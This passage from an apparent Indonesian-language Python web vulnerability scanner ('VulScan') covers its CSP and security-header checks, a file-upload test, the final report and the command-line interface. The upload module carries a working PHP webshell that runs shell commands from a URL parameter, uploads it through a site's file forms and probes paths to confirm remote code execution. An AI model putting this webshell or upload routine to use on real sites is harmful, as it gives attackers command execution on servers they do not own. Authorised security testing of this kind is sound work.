    if "unsafe-eval" in csp:
        issues.append("'unsafe-eval' di-set — eval() dan Function() diizinkan")
    if re.search(r"script-src[^;]*\*", csp):
        issues.append("script-src menggunakan wildcard '*' — semua domain diizinkan")
    if "data:" in csp:
        issues.append("'data:' di-set — data URI dapat memuat skrip")
    if re.search(r"script-src\s+https?:", csp) and "nonce" not in csp and "hash" not in csp:
        issues.append("script-src tanpa nonce/hash — mungkin bisa di-bypass")
    if not re.search(r"default-src|script-src", csp):
        issues.append("Tidak ada default-src atau script-src — CSP tidak lengkap")
    if "http://" in csp:
        issues.append("Sumber HTTP (bukan HTTPS) diizinkan — rentan MITM injection")

    for issue in issues:
        add_vuln("CSP", issue)
        result_row(VULN, issue)
        found_any = True

    if not found_any:
        result_row(SAFE, "CSP terlihat cukup ketat (tidak ada kelemahan umum)")

    # Cek header keamanan lainnya
    headers_check = {
        "X-Frame-Options":        "Clickjacking protection",
        "X-Content-Type-Options": "MIME sniffing protection",
        "Strict-Transport-Security": "HSTS",
        "Referrer-Policy":        "Referrer leakage protection",
        "Permissions-Policy":     "Feature Policy",
    }
    missing = [f"{h} ({desc})" for h, desc in headers_check.items() if h not in resp.headers]
    if missing:
        result_row(WARN, f"Header keamanan tidak ada: {', '.join(missing)}")

# ═══════════════════════════════════════════════════════
#  MODUL 11 — FILE UPLOAD VULNERABILITY
# ═══════════════════════════════════════════════════════

UPLOAD_WEBSHELL_PHP = b"<?php echo 'VULSCAN_RCE:'.shell_exec($_GET['c']); ?>"
UPLOAD_WEBSHELL_NAME = "test_upload.php"

def scan_upload(target_url: str):
    section("File Upload Vulnerability")
    found_any = False
    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    soup = BeautifulSoup(resp.text, "html.parser")
    upload_forms = []
    for form in soup.find_all("form"):
        if form.find("input", {"type": "file"}):
            action = form.get("action", "")
            method = form.get("method", "post").lower()
            p = urllib.parse.urlparse(target_url)
            if action.startswith("http"):
                furl = action
            elif action.startswith("/"):
                furl = f"{p.scheme}://{p.netloc}{action}"
            elif action in ("", "#"):
                furl = target_url
            else:
                furl = target_url.rstrip("/") + "/" + action
            upload_forms.append({"url": furl, "method": method, "form": form})

    if not upload_forms:
        result_row(INFO, "Tidak ada form upload file ditemukan di halaman ini"); return

    print(f"  {INFO} Ditemukan {len(upload_forms)} form upload — mencoba upload PHP webshell...")
    for i, uf in enumerate(upload_forms):
        form_el = uf["form"]
        file_input = form_el.find("input", {"type": "file"})
        file_field = file_input.get("name", "file")

        other_data = {}
        for inp in form_el.find_all("input"):
            t = inp.get("type","text").lower()
            n = inp.get("name","")
            if not n or t in ("file","submit","button","reset","image"): continue
            other_data[n] = inp.get("value","") or ("1" if t=="hidden" else "test")

        try:
            files = {file_field: (UPLOAD_WEBSHELL_NAME, UPLOAD_WEBSHELL_PHP, "application/x-php")}
            r = SESSION.post(uf["url"], files=files, data=other_data,
                             timeout=TIMEOUT, verify=False, allow_redirects=True)
        except Exception as e:
            result_row(WARN, f"Upload error form #{i+1}: {e}"); continue

        # Cek apakah upload ditolak
        blocked_signals = re.compile(
            r"not allowed|tidak diizinkan|invalid file|file type|only image|"
            r"extension not|rejected|error|gagal|failed",
            re.IGNORECASE,
        )
        if blocked_signals.search(r.text):
            result_row(SAFE, f"Form #{i+1} — server menolak file PHP")
            continue

        # Coba akses file yang di-upload
        possible_paths = [
            f"/uploads/{UPLOAD_WEBSHELL_NAME}",
            f"/upload/{UPLOAD_WEBSHELL_NAME}",
            f"/files/{UPLOAD_WEBSHELL_NAME}",
            f"/images/{UPLOAD_WEBSHELL_NAME}",
        ]
        base = urllib.parse.urlparse(target_url)
        base_root = f"{base.scheme}://{base.netloc}"
        for path in possible_paths:
            r2 = get(base_root + path + "?c=id")
            if r2 and "VULSCAN_RCE:" in r2.text:
                detail = f"File Upload RCE! | form #{i+1} | shell accessible: {base_root+path}"
                add_vuln("FileUpload", detail)
                result_row(VULN, detail)
                found_any = True
                break
        else:
            # Upload mungkin berhasil tapi kita tidak tahu path-nya
            if r.status_code == 200 and not blocked_signals.search(r.text):
                detail = f"File Upload — server tidak menolak PHP | form #{i+1} (path tidak diketahui, verifikasi manual)"
                add_vuln("FileUpload", detail)
                result_row(WARN, detail)
                found_any = True

    if not found_any:
        result_row(SAFE, "Tidak ditemukan kerentanan File Upload")

# ═══════════════════════════════════════════════════════
#  LAPORAN AKHIR
# ═══════════════════════════════════════════════════════

def print_final_report(target_url: str, modules_run: list):
    total = sum(len(v) for v in RESULTS.values())
    sep = "═" * 56

    print(f"\n{C}{B}{sep}")
    print(f"  LAPORAN AKHIR — VulScan")
    print(f"{sep}{RS}")
    print(f"  URL    : {target_url}")
    print(f"  Modul  : {', '.join(modules_run)}")
    print(f"  Total Vulnerability Terkonfirmasi : {R}{B}{total}{RS}")
    print(f"{C}{sep}{RS}")

    if RESULTS:
        for module, items in RESULTS.items():
            print(f"\n  {R}{B}[{module}] — {len(items)} temuan:{RS}")
            for item in items:
                for line in item.split("\n"):
                    print(f"    {R}→ {line}{RS}")
    else:
        print(f"\n  {G}Tidak ada vulnerability yang terkonfirmasi dari modul yang dijalankan.{RS}")

    print(f"\n  {Y}⚠  Gunakan VulScan HANYA pada sistem yang Anda miliki / izinkan.{RS}")
    print(f"{C}{'═'*56}{RS}\n")

# ═══════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        prog="vulscan",
        description="VulScan — Web Vulnerability Scanner (XSS, SQLi, CMDi, LFI, CSRF, dll)",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog="""Contoh:
  python vulscan.py -url http://target.com/login.php -all
  python vulscan.py -url http://target.com/page?id=1 -xss -sql -cmdi
  python vulscan.py -url http://target.com/search?q=1 -xss -sqliblind -lfi
        """
    )
    parser.add_argument("-url", required=True, metavar="URL", help="URL target")
    parser.add_argument("-all",       action="store_true", help="Jalankan semua modul")
    parser.add_argument("-xss",       action="store_true", help="XSS (Reflected + DOM + Stored)")
    parser.add_argument("-sql",       action="store_true", help="SQL Injection + Admin Bypass")
    parser.add_argument("-sqliblind", action="store_true", help="SQL Injection Blind (time-based)")
    parser.add_argument("-cmdi",      action="store_true", help="Command Injection")
    parser.add_argument("-lfi",       action="store_true", help="Local File Inclusion")
    parser.add_argument("-csrf",      action="store_true", help="CSRF Detection")
    parser.add_argument("-brute",     action="store_true", help="Brute Force Login")
    parser.add_argument("-redirect",  action="store_true", help="Open HTTP Redirect")
    parser.add_argument("-session",   action="store_true", help="Weak Session IDs")
    parser.add_argument("-csp",       action="store_true", help="CSP Header Analysis")
    parser.add_argument("-upload",    action="store_true", help="File Upload Vulnerability")
    

    args = parser.parse_args()

    active = [f for f in ["xss","sql","sqliblind","cmdi","lfi","csrf","brute",
                           "redirect","session","csp","upload"] if getattr(args, f)]
    if not active and not args.all:
        parser.error("Pilih minimal satu modul, atau gunakan -all untuk semua")

    if args.all:
        active = ["xss","sql","sqliblind","cmdi","lfi","csrf","brute","redirect","session","csp","upload"]

    banner()

    url = args.url.strip()
    if not url.startswith(("http://","https://")):
        url = "http://" + url
        print(f"  {WARN} Protocol tidak ada → menggunakan: {url}")

    print(f"\n  {B}Target : {url}{RS}")
    print(f"  {B}Modul  : {', '.join(active)}{RS}")

    module_map = {
        "xss":       scan_xss,
        "sql":       scan_sqli,
        "sqliblind": scan_sqliblind,
        "cmdi":      scan_cmdi,
        "lfi":       scan_lfi,
        "csrf":      scan_csrf,
        "brute":     scan_brute,
        "redirect":  scan_redirect,
        "session":   scan_session,
        "csp":       scan_csp,
        "upload":    scan_upload,
    }

    for mod in active:
        module_map[mod](url)

    print_final_report(url, active)


if __name__ == "__main__":
    main()
